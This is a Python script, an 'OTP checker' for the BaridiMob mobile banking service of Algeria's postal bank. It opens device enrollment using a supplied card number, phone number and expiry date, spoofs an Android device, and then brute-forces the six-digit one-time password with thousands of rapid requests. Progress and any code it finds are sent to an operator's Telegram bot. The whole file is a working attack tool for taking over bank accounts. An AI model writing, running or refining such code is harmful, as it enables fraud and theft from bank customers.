import datetime
import hashlib
import base64
import random
import time
import requests
import json
import uuid

# Configuration
BASE_URL = "https://baridimob.poste.dz"
REAL_HEADERS = {
    "Accept": "application/json, application/*+json",
    "Spec-Revision": "29200428",
    "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 9; SM-X910N Build/PQ3A.190705.09121607)",
    "Content-Type": "application/x-www-form-urlencoded",
    "Host": "baridimob.poste.dz",
    "Connection": "Keep-Alive"
}

# Telegram Configuration - EDIT THESE
TELEGRAM_BOT_TOKEN = "YOUR_BOT_TOKEN_HERE"
TELEGRAM_CHAT_ID = "YOUR_CHAT_ID_HERE"

# Real Public Key extracted from api.log
REAL_PUB_KEY = "3082010a0282010100a9ceb9b6f082da37bbc76197730eadf2b0cd24d15a0f970cdcc82e9ea8cc5b3e5c03b764ab8bbe46460992be9c3838fd27ae2950a7faaf8f1fccb37e82a30ae9fdb4c2348d8da49de82921bcb7303dabfba9e7fd88196265b5e774021c791be4051386d4a5f714a945386497f31398cd1badb6aa2dbb27424e14740f25e15427beae8092bf23dc6ac94c2488f25253ac8e7dc9bb6950ff6516a4a1a845398a1f4239fb255dea888846cb9ecf882a39878156a016892fc2305a2e2629da487a104c1010ea8217b675d6fb7cac6be25067cd74301e35303603334621cfc4562e2fccc7cf409b2574be6b66e1d2c59d04e4381f988cbc562343b4b6c38af07256290203010001"

def send_telegram_notification(text):
    """Sends a notification to Telegram."""
    if TELEGRAM_BOT_TOKEN == "YOUR_BOT_TOKEN_HERE" or TELEGRAM_CHAT_ID == "YOUR_CHAT_ID_HERE":
        return
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    try:
        requests.post(url, data={"chat_id": TELEGRAM_CHAT_ID, "text": text, "parse_mode": "Markdown"}, timeout=10)
    except Exception as e:
        print(f"\n[!] Telegram Notification Failed: {str(e)}")

def generate_mb_model(fields):
    """Generates a pseudo-security token based on fields."""
    random_bytes = bytes([random.randint(0, 255) for _ in range(24)])
    token = base64.b64encode(random_bytes).decode('ascii')
    timestamp = int(time.time() * 1000)
    return f"{token}-{timestamp}-{'&'.join(fields)}"

def generate_stamp():
    seed = f"{time.time()}{random.random()}{random.randint(0, 999999)}"
    return hashlib.sha512(seed.encode()).hexdigest()

def format_phone_mobile(phone):
    digits = ''.join(c for c in phone if c.isdigit())
    if len(digits) == 10:
        return f"{digits[:4]} {digits[4:]}"
    return digits

def resend_otp(session, otp_id):
    """Triggers the Resend OTP endpoint."""
    print(f"\n[♻️] Requesting OTP Resend for ID: {otp_id}...")
    url_resend = f"{BASE_URL}/mobilebank/service/enroll/resend/otp"
    payload_resend = {
        "int_otpId": otp_id,
        "language": "en",
        "locale": "en",
        "timeZone": "GMT+01:00",
        "localeSource": "failed",
        "stamp": generate_stamp()
    }
    try:
        resp = session.post(url_resend, data=payload_resend, timeout=10)
        if resp.status_code == 200:
            print("[✅] Resend request successful. Check your phone.")
            send_telegram_notification(f"🔄 **OTP Resent** for session `{otp_id}`")
            return True
        else:
            print(f"[❌] Resend failed. Status: {resp.status_code} | {resp.text}")
            return False
    except Exception as e:
        print(f"[!] Resend Error: {str(e)}")
        return False

def start_checker():
    print("====================================================")
    print("      BARIDIMOB OTP CHECKER V2.2 - SMART            ")
    print("====================================================")
    
    card = input("Enter Card Number: ").strip()
    phone = input("Enter Phone Number: ").strip()
    expiry = input("Enter Expiry (MM/YY): ").strip()

    session = requests.Session()
    session.headers.update(REAL_HEADERS)
    url_next = f"{BASE_URL}/mobilebank/service/enrollment/nextStep"
    device_id = str(uuid.uuid4())

    # Step 0: Warmup
    print(f"\n[1/3] Establishing session for {card[-4:]}...")
    server_mb_model = None
    try:
        warmup_payload = {"language": "en", "locale": "en", "stamp": generate_stamp()}
        warmup_resp = session.post(url_next, data=warmup_payload, timeout=10)
        if warmup_resp.status_code == 200:
            data = warmup_resp.json()
            for inp in data.get("step", {}).get("inputs", []):
                if inp.get("id") == "mb_model":
                    server_mb_model = inp.get("value")
                    break
    except: pass

    # Step 1: Initialize Enrollment
    print(f"[2/3] Sending enrollment request...")
    payload_init = {
        "language": "en", "locale": "en", "timeZone": "GMT+01:00",
        "param.ext_phone": format_phone_mobile(phone),
        "param.ext_cardNumber": card,
        "param.mb_model": server_mb_model or generate_mb_model(['ext_phone', 'ext_cardNumber', 'ext_cardExpiryDate']),
        "param.ext_cardExpiryDate": expiry,
        "localeSource": "failed",
        "stamp": generate_stamp()
    }

    try:
        resp = session.post(url_next, data=payload_init, timeout=10)
        if resp.status_code == 200:
            data = resp.json()
            otp_id = data.get("data", {}).get("otpId")
            client_id = data.get("data", {}).get("int_extClientId")
            
            if not otp_id or not client_id:
                for inp in data.get("step", {}).get("inputs", []):
                    if inp.get("id") == "int_otpId": otp_id = inp.get("value")
                    if inp.get("id") == "int_extClientId": client_id = inp.get("value")
            
            if otp_id:
                print(f"[+] Session Ready. OTP ID: {otp_id} | Client ID: {client_id or 'Unknown'}")
                send_telegram_notification(f"🚀 **Enrollment Started**\nCard: `{card[-4:]}`\nSession: `{otp_id}`")

                while True:
                    print("\n--- Interactive Menu ---")
                    print("[1] Start Automated Smart Scan")
                    print("[2] Resend OTP to phone")
                    print("[3] Exit")
                    choice = input("Select an option: ").strip()

                    if choice == "1":
                        ref_otp_str = input("Enter Reference OTP: ").strip()
                        if not ref_otp_str.isdigit(): continue
                        
                        count = int(input("Total attempts (Default 5000): ") or "5000")
                        delay = float(input("Enter delay (Default 0.01s): ") or "0.01")
                        
                        is_test = input("Use Zero Offset for testing? (y/n): ").strip().lower() == 'y'
                        offset = 0 if is_test else random.randint(50, 250) * random.choice([-1, 1])
                        center_otp = int(ref_otp_str) + offset
                        
                        print(f"\n[🚀] SMART SEARCH V2.5 STARTED")
                        print(f"      - Mode: {'TESTING (Zero Offset)' if is_test else 'SMART (Random Offset)'}")
                        print(f"      - Aiming at: {center_otp:06d}")
                        print(f"      - Range: +/- {count//2}")
                        
                        send_telegram_notification(f"🔍 **Smart Search V2.5**\nCenter: `{center_otp:06d}`\nMode: `{'Test' if is_test else 'Smart'}`")

                        final_fields = ["int_otpId", "int_otp", "int_extClientId", "mb_deviceId!", "mb_deviceName!", "mb_devicePublicKey!", "mb_devicePublicKeyAlgorithm!"]
                        
                        for i in range(count):
                            # Perfect expanding search: 0, 1, -1, 2, -2...
                            step = (i + 1) // 2
                            val = center_otp + step if i % 2 == 0 else center_otp - step
                            if val < 0 or val > 999999: continue
                            
                            current_otp = f"{val:06d}"
                            if i % 10 == 0:
                                print(f"      - Scanning: {current_otp} ({i+1}/{count})...", end="\r")
                            
                            payload_verify = {
                                "param.int_otpId": otp_id,
                                "param.int_otp": current_otp,
                                "param.int_extClientId": client_id,
                                "param.mb_deviceId": device_id,
                                "param.mb_deviceName": "samsung SM-X910N",
                                "param.mb_devicePublicKeyAlgorithm": "RSA 2048",
                                "param.mb_devicePublicKey": REAL_PUB_KEY,
                                "param.mb_model": generate_mb_model(final_fields),
                                "language": "en",
                                "locale": "en_US",
                                "timeZone": "GMT+02:00",
                                "localeSource": "failed",
                                "stamp": generate_stamp()
                            }
                            
                            try:
                                v_resp = session.post(url_next, data=payload_verify, timeout=8)
                                if v_resp.status_code == 200:
                                    v_data = v_resp.json()
                                    res_code = v_data.get("result")
                                    
                                    if res_code == 0:
                                        print(f"\n\n[🎯] SUCCESS! OTP VALIDATED: {current_otp}")
                                        send_telegram_notification(f"🎯 **OTP FOUND & FINALIZED!**\nCode: `{current_otp}`\nCard: `{card[-4:]}`")
                                        return
                                    
                                    if is_test:
                                        print(f"      - {current_otp}: Result {res_code} ({v_data.get('message', 'No message')})")
                                elif v_resp.status_code == 403:
                                    print(f"\n[!] Blocked/Session Expired at {current_otp} (403 Forbidden)")
                                    return
                                else:
                                    if is_test: print(f"      - {current_otp}: HTTP {v_resp.status_code}")
                            except Exception as e:
                                if is_test: print(f"      - {current_otp}: Error {str(e)}")
                                
                            if delay > 0:
                                time.sleep(delay)
                        print("\n[!] Scan finished without success.")
                    elif choice == "2":
                        resend_otp(session, otp_id)
                    elif choice == "3":
                        return
            else:
                print(f"\n[!] Enrollment failed. Check your data.")
        else:
            print(f"\n[!] Server Error: {resp.status_code}")
    except Exception as e:
        print(f"\n[!] Connection Error: {str(e)}")

if __name__ == "__main__":
    start_checker()
